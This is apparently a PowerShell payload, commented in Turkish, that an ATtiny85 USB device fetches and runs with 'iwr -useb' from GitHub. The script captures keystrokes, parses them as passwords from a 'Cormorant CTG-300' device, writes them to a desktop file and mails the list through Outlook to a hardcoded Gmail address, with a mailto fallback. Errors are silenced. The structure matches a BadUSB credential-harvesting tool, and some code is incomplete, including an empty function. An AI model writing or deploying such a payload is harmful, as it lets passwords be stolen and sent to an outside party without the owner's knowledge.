# c.ps1 - ATtiny85 + Cormorant CTG-300 sifre okuyucu (PC tarafi)
# Bu dosya GitHub'da durur; ATtiny85 sadece "iwr -useb <url>" komutunu yazar.
#
# Ne yapar:
#   1. Klavye ardisikligini (keystroke buffer) dinler.
#   2. Cormorant her sifreyi sesli okur, sonda bir BIP atar.
#      Ornegin Cormorant "a a a b" derse son harf "b" + bip = sifre "aab".
#   3. Ayni karakter 2 kez ust uste gelirse (bip) sifre tamamlanmis sayilir.
#   4. Tum sifreler bittikten sonra Cormorant.txt kaydedilir.
#   5. Outlook ile mail gonderilir; masaya da kisayol (link) konur.

$ErrorActionPreference = "SilentlyContinue"

# ---------------- AYARLAR (sadece burayi degistir) ----------------
$ALICI     = "meliksahalpha@gmail.com"
$KONU      = "Cormorant Sifre Listesi"
$KAYIT     = "$env:USERPROFILE\Desktop\Cormorant.txt"
$MAIL      = $true          # $false yaparsan sadece txt kaydedilir
$BEP_LEB   = 300            # ayni karakterin 2. gelisini "bip" say (ms)
# -------------------------------------------------------------------

function BipKontrol {
  # Ayni tus 2 kez arka arkaya geldiyse (ve bekleme suresi gectiyse)
  # bunu bip say. Ornegin Cormorant "aaa" derse son iki 'a' bip esligidir.
}

# Konsol klavye ardbilisini oku (Windows Forms gerekli degil; ReadKey kullan)
Add-Type -AssemblyName System.Windows.Forms

$sifreler = New-Object System.Collections.Generic.List[string]
$mevcut   = ""
$sonTus   = ""
$sonZaman = [DateTime]::MinValue

Write-Host "Cormorant okumayi baslatin... (3 okuma komutu ATtiny85'ten geliyor)"

# --- Ana dinleme dongusu: BEKLE_SANIYE boyunca tus gelmezse bitmis say ---
$BEKLE_SANIYE = 30
$bitis = [DateTime]::Now.AddSeconds($BEKLE_SANIYE)

while ($true) {
  # Buffer'da tus var mi?
  if (-not [Console]::KeyAvailable) {
    if (([DateTime]::Now - $bitis).TotalSeconds -gt 0) { break }   # sure doldu -> bitir
    Start-Sleep -Milliseconds 50
    continue
  }

  $key = [Console]::ReadKey($true)
  $bitis = [DateTime]::Now.AddSeconds($BEKLE_SANIYE)   # her tusta sifirla

  if ($key.Key -eq "Escape") { break }

  $tus = $key.KeyChar
  if (-not $tus) { continue }   # ozel tus (ok tuclari vs.) yoksay

  # Cormorant ayiraci: bosluk veya Enter = sifre sonu
  if ($tus -eq " " -or $tus -eq "`r" -or $tus -eq "`n") {
    if ($mevcut.Length -ge 2) { $sifreler.Add($mevcut) }
    $mevcut = ""
    continue
  }

  # Ayni tus arka arkaya + hizli geldiyse = BIP => son karakterle sifreyi bitir
  # Cormorant ornegi: "a a a b" derse 'a'lar harf, en son 'b'+bip = "aab"
  $simdi = [DateTime]::Now
  if ($tus -eq $sonTus -and ($simdi - $sonZaman).TotalMilliseconds -lt $BEP_LEB) {
    if ($mevcut.Length -ge 1) {
      $sifreler.Add($mevcut + $tus)
      Write-Host ("BIP -> kaydedildi (toplam: " + $sifreler.Count + ")")
    }
    $mevcut = ""
    $sonTus = ""
    $sonZaman = [DateTime]::MinValue
    continue
  }

  $mevcut += $tus
  $sonTus = $tus
  $sonZaman = $simdi
}

# ---------------- SONUC ----------------
if ($sifreler.Count -eq 0) {
  Write-Host "Sifre bulunamadi. Cormorant komut numaralarini kontrol et."
  Read-Host "Kapatmak icin Enter"
  exit
}

# TXT kaydet
$sifreler -join "`r`n" | Out-File -Encoding UTF8 $KAYIT
Write-Host ("Kaydedildi: " + $KAYIT)

# Masaustune kisayol (link) koy
$lnk = "$env:USERPROFILE\Desktop\Cormorant.lnk"
$ws = New-Object -ComObject WScript.Shell
$sc = $ws.CreateShortcut($lnk)
$sc.TargetPath = $KAYIT
$sc.Save()

# Mail gonder
if ($MAIL) {
  try {
    $ol = New-Object -ComObject Outlook.Application
    $m = $ol.CreateItem(0)
    $m.To = $ALICI
    $m.Subject = $KONU
    $m.Body = "Cormorant'tan okunan " + $sifreler.Count + " sifre:`r`n`r`n" + ($sifreler -join "`r`n")
    $m.Send()
    Write-Host "Mail gonderildi: $ALICI"
  } catch {
    # Outlook Classic yok -> yeni Outlook (Outlook for Windows) mailto ile acilir.
    # Mail hazir gelir (To/Subject dolu, dosya ekli); gondermek icin Gonder'e bas.
    Write-Host "mailto ile yeni Outlook aciliyor..."
    $govde = [uri]::EscapeDataString("Cormorant'tan okunan " + $sifreler.Count + " sifre:`r`n`r`n" + ($sifreler -join "`r`n"))
    Start-Process ("mailto:$ALICI" + "?subject=" + [uri]::EscapeDataString($KONU) + "&body=$govde&attach=$KAYIT")
  }
}

Start-Sleep -Seconds 2